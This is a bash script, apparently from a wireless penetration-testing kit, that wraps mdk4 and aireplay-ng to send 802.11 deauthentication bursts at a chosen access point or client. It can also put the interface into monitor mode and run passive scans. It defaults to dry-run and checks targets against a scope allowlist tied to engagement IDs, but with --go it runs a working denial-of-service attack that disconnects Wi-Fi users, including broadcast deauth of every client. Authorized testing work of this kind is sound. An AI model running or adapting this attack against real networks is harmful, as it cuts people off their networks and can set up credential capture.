#!/usr/bin/env bash
# deauth.sh — scoped, pulsed 802.11 deauthentication wrapper (mdk4 / aireplay-ng).
# Default: DRY-RUN, one short burst, only BSSIDs present in config/scope.conf.
set -euo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=lib/common.sh
source "$HERE/lib/common.sh"

USAGE='Usage: deauth.sh --iface IFACE --bssid MAC --channel CH [options]

  --iface IFACE        monitor-mode interface (e.g. wlan0mon)
  --bssid MAC          target AP; must be in config/scope.conf
  --channel CH         802.11 channel of the target
  --client MAC         target one client (default: broadcast deauth)
  --pulse N            number of bursts, default 1 (max 20)
  --burst-ms MS        length of each burst, default 2000 (500..10000)
  --interval SEC       idle between bursts, default 10
  --continuous         repeat until --max-seconds (default 60, max 600)
  --max-seconds N      hard cap for --continuous
  --scan               passive scan for in-scope APs, then exit (needs airodump-ng)
  --scan-seconds N     scan length, default 20
  --monitor            put IFACE into monitor mode (restored by teardown.sh)
  --run-dir DIR        reuse a run directory
  --go                 execute (default: dry-run)
  -h, --help           this text

Examples:
  sudo bin/deauth.sh --iface wlan0mon --scan --go
  sudo bin/deauth.sh --iface wlan0mon --bssid de:ad:be:ef:00:01 --channel 6
  sudo bin/deauth.sh --iface wlan0mon --bssid de:ad:be:ef:00:01 --channel 6 \
       --client aa:bb:cc:dd:ee:ff --pulse 3 --go'

IFACE=""; BSSID=""; CHANNEL=""; CLIENT=""
PULSE=1; BURST_MS=2000; INTERVAL=10; CONTINUOUS=0; MAX_SECONDS=60
SCAN=0; SCAN_SECONDS=20; MONITOR=0; RUN_DIR_ARG=""

while (( $# )); do
  case "$1" in
    --iface)        IFACE="${2:?}"; shift 2 ;;
    --bssid)        BSSID="${2:?}"; shift 2 ;;
    --channel)      CHANNEL="${2:?}"; shift 2 ;;
    --client)       CLIENT="${2:?}"; shift 2 ;;
    --pulse)        PULSE="${2:?}"; shift 2 ;;
    --burst-ms)     BURST_MS="${2:?}"; shift 2 ;;
    --interval)     INTERVAL="${2:?}"; shift 2 ;;
    --continuous)   CONTINUOUS=1; shift ;;
    --max-seconds)  MAX_SECONDS="${2:?}"; shift 2 ;;
    --scan)         SCAN=1; shift ;;
    --scan-seconds) SCAN_SECONDS="${2:?}"; shift 2 ;;
    --monitor)      MONITOR=1; shift ;;
    --run-dir)      RUN_DIR_ARG="${2:?}"; shift 2 ;;
    --go)           set_go; shift ;;
    --dry-run)      set_dry; shift ;;
    -h|--help)      printf '%s\n' "$USAGE"; exit 0 ;;
    *)              usage_die 2 "unknown argument: $1"$'\n\n'"$USAGE" ;;
  esac
done

[[ -n "$IFACE" ]] || usage_die 2 "missing --iface"$'\n\n'"$USAGE"
validate_iface "$IFACE"
[[ "$PULSE" =~ ^[0-9]+$ ]] || die "--pulse must be an integer"
(( PULSE >= 1 && PULSE <= 20 )) || die "--pulse must be 1..20 (flood guard)"
[[ "$BURST_MS" =~ ^[0-9]+$ ]] || die "--burst-ms must be an integer"
(( BURST_MS >= 500 && BURST_MS <= 10000 )) || die "--burst-ms must be 500..10000"
[[ "$INTERVAL" =~ ^[0-9]+$ ]] || die "--interval must be an integer"
(( INTERVAL >= 1 && INTERVAL <= 600 )) || die "--interval must be 1..600"
[[ "$MAX_SECONDS" =~ ^[0-9]+$ ]] || die "--max-seconds must be an integer"
(( MAX_SECONDS >= 1 && MAX_SECONDS <= 600 )) || die "--max-seconds must be 1..600"
[[ "$SCAN_SECONDS" =~ ^[0-9]+$ ]] || die "--scan-seconds must be an integer"
(( SCAN_SECONDS >= 5 && SCAN_SECONDS <= 120 )) || die "--scan-seconds must be 5..120"

mode_banner
require_root
scope_load
RUN_DIR="$(new_run_dir deauth "$RUN_DIR_ARG")"
set_current_link "$RUN_DIR"
events="$RUN_DIR/events.jsonl"
log "run dir: $RUN_DIR"

# ---------- passive scan mode ----------
if (( SCAN )); then
  check_cmd airodump-ng "install aircrack-ng"
  if ! is_dry && ! ip link show dev "$IFACE" >/dev/null 2>&1; then
    die "interface $IFACE does not exist"
  fi
  csv="$RUN_DIR/scan"
  printf '  %s$%s timeout %ss airodump-ng --output-format csv -w %q %q\n' \
    "$C_DIM" "$C_RST" "$SCAN_SECONDS" "$csv" "$IFACE" >&2
  if ! is_dry; then
    timeout "$SCAN_SECONDS" airodump-ng --output-format csv -w "$csv" "$IFACE" >/dev/null 2>&1 || true
  fi
  printf '%sIn-scope BSSIDs from a %ss passive scan:%s\n' "$C_CYN" "$SCAN_SECONDS" "$C_RST" >&2
  found=0
  if ! is_dry; then
    f="$(ls "$csv"-*.csv 2>/dev/null | head -n1 || true)"
    if [[ -n "$f" ]]; then
      while IFS=',' read -r b ch ssid; do
        b="$(norm_mac "${b// /}")"
        ch="${ch// /}"
        ssid="${ssid%$'\r'}"
        if scope_bssid_allowed "$b"; then
          printf '  %s  ch=%-3s  ssid=%s\n' "$b" "$ch" "${ssid:-<hidden>}" >&2
          found=1
        fi
      done < <(awk -F',' 'NR>2 && $1 ~ /^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$/ {gsub(/ /,"",$1); gsub(/ /,"",$4); print $1","$4","$14}' "$f")
    fi
  else
    warn "dry-run: scan not executed; candidates will appear here with --go."
  fi
  (( found )) || log "no allowlisted BSSID observed (or scan unavailable)."
  exit 0
fi

# ---------- deauth mode ----------
[[ -n "$BSSID" ]] || usage_die 2 "missing --bssid (or use --scan)"$'\n\n'"$USAGE"
[[ -n "$CHANNEL" ]] || usage_die 2 "missing --channel"$'\n\n'"$USAGE"
BSSID="$(norm_mac "$BSSID")"
if [[ -n "$CLIENT" ]]; then
  CLIENT="$(norm_mac "$CLIENT")"
  is_mac "$CLIENT" || die "invalid --client MAC: $CLIENT"
  is_multicast_mac "$CLIENT" && die "refusing multicast client MAC: $CLIENT"
fi
validate_channel "$CHANNEL"
assert_bssid_in_scope "$BSSID"

TOOL=""
if command -v mdk4 >/dev/null 2>&1; then TOOL=mdk4
elif command -v aireplay-ng >/dev/null 2>&1; then TOOL=aireplay
else check_cmd mdk4 "install mdk4"; check_cmd aireplay-ng "or aircrack-ng"; TOOL=mdk4; fi

if ! is_dry && ! ip link show dev "$IFACE" >/dev/null 2>&1; then
  die "interface $IFACE does not exist"
fi
save_iface_state "$RUN_DIR" "$IFACE"

if (( MONITOR )); then
  check_cmd iw "install iw"
  log "switching $IFACE to monitor mode"
  run_cmd ip link set dev "$IFACE" down
  run_cmd iw dev "$IFACE" set type monitor
  run_cmd ip link set dev "$IFACE" up
fi

if ! is_dry && command -v iw >/dev/null 2>&1; then
  cur_type="$(iw dev "$IFACE" info 2>/dev/null | sed -n 's/^[[:space:]]*type \([A-Za-z_]*\).*/\1/p' | head -n1 || true)"
  [[ "$cur_type" == "monitor" ]] || warn "$IFACE is '$cur_type', not monitor — deauth injection will likely fail."
fi

if [[ "$TOOL" == aireplay ]]; then
  # aireplay-ng does not take a channel argument; park the radio first.
  if command -v iw >/dev/null 2>&1; then
    run_cmd iw dev "$IFACE" set channel "$CHANNEL"
  else
    warn "iw not found — ensure $IFACE is already tuned to channel $CHANNEL."
  fi
fi

if [[ -n "$CLIENT" ]]; then
  scope_note="unicast client $CLIENT"
else
  scope_note="BROADCAST (all clients)"
  warn "no --client given: deauth will be broadcast to every client of $BSSID."
fi

printf '%sPlan:%s %s via %s, channel %s, %s burst(s) x %sms, gap %ss%s\n' \
  "$C_CYN" "$C_RST" "$BSSID" "${TOOL/aireplay/aireplay-ng}" "$CHANNEL" \
  "$PULSE" "$BURST_MS" "$INTERVAL" \
  "$( (( CONTINUOUS )) && printf ', continuous cap %ss' "$MAX_SECONDS" )" >&2
printf '     target: %s\n' "$scope_note" >&2
log "scope enforcement: ${ENGAGEMENT_ID:-<no id>} / ${AUTHORIZATION_REF:-<no ref>}"

burst_secs="$(printf '%d.%03d' $((BURST_MS / 1000)) $((BURST_MS % 1000)))"

do_burst() { # do_burst <n>
  local n="$1"
  local -a cmd
  if [[ "$TOOL" == mdk4 ]]; then
    cmd=(timeout "${burst_secs}s" mdk4 "$IFACE" d -c "$CHANNEL" -b "$BSSID")
    [[ -n "$CLIENT" ]] && cmd+=(-s "$CLIENT")
  else
    cmd=(timeout "${burst_secs}s" aireplay-ng --deauth 5 -a "$BSSID")
    [[ -n "$CLIENT" ]] && cmd+=(-c "$CLIENT")
    cmd+=("$IFACE")
  fi
  run_cmd "${cmd[@]}"
  event_log "$events" "$(printf '{"ts":"%s","event":"deauth_burst","n":%s,"bssid":"%s","client":"%s","channel":%s,"tool":"%s","dry_run":%s,"engagement":"%s"}' \
    "$(date -Is)" "$n" "$BSSID" "${CLIENT:-broadcast}" "$CHANNEL" "$TOOL" \
    "$( (( DRY_RUN )) && echo true || echo false )" \
    "$(json_escape "${ENGAGEMENT_ID:-}")")"
}

if (( CONTINUOUS )); then
  warn "continuous mode requested; hard cap ${MAX_SECONDS}s"
  start=$(date +%s); n=0
  while (( $(date +%s) - start < MAX_SECONDS )); do
    n=$((n+1)); do_burst "$n"
    is_dry && break
    sleep "$INTERVAL"
  done
else
  for ((n=1; n<=PULSE; n++)); do
    do_burst "$n"
    is_dry && break
    if (( n < PULSE )); then sleep "$INTERVAL"; fi
  done
fi

ok "done — events: $events"
printf 'Teardown / restore radio: %s\n' "$T16_ROOT/bin/teardown.sh --go --run-dir $(printf '%q' "$RUN_DIR")" >&2
